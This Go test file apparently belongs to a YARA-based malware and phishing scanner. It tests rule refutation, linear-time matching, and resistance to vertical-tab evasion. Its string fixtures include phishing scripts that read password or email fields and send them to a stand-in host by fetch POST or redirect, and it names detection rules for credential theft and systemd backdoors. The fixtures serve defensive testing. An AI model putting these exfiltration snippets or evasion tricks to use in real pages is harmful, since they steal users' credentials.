package yara

import (
	"strings"
	"testing"
	"time"
)

func TestMatchRefutedOnlyJudgesItsRules(t *testing.T) {
	clean := []byte("<script>fetch('https://api.example.workers.dev/v1/products')</script>")
	for rule, want := range map[string]bool{
		"phishing_workers_dev_exfil":         true,
		"phishing_credential_exfil":          true,
		"backdoor_systemd_service":           true,
		"backdoor_systemd_service_malicious": true,
		"webshell_generic":                   false,
	} {
		if got := MatchRefuted(rule, clean); got != want {
			t.Errorf("MatchRefuted(%s) = %t, want %t", rule, got, want)
		}
	}
}

func TestWorkersOwnAPIStaysLinear(t *testing.T) {
	for name, content := range map[string]string{
		"forms":        strings.Repeat("<form action=/a></form>", 20_000),
		"open forms":   strings.Repeat("<form a='", 40_000),
		"addresses":    "<form action=/a>" + strings.Repeat(".workers.dev ", 40_000) + strings.Repeat(" ", 3_000) + "new FormData",
		"password use": "<form action=/a>" + strings.Repeat("password ", 50_000) + strings.Repeat(" ", 3_000) + ".workers.dev",
	} {
		t.Run(name, func(t *testing.T) {
			start := time.Now()
			workersOwnAPI([]byte(content))
			if took := time.Since(start); took > 5*time.Second {
				t.Errorf("judging %d bytes took %s", len(content), took)
			}
		})
	}
}

// Scripts and YARA count a vertical tab as white space, Go patterns do not.
func TestVerticalTabHidesNoWorkersLogin(t *testing.T) {
	const send = "fetch('https://drop.example.workers.dev/', {method: 'POST', body: s})</script>"
	for name, page := range map[string]string{
		"field made by script": "<script>i.name =\v'password'; s = i.value; " + send,
		"field read by script": "<form action=/login><input type=password id=p></form><script>s = p.\vvalue; " + send,
		"redirect":             "<input type=email id=e><script>location.href =\v'https://drop.example.workers.dev/?e=' + e.value</script>",
		"redirect address":     "<input type=email id=e><script>location.href = 'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
		"both":                 "<input type=email id=e><script>location.href =\v'https://a\vb@drop.example.workers.dev/?e=' + mail</script>",
	} {
		if MatchRefuted("phishing_credential_exfil", []byte(page)) {
			t.Errorf("%s: match refuted", name)
		}
	}
}
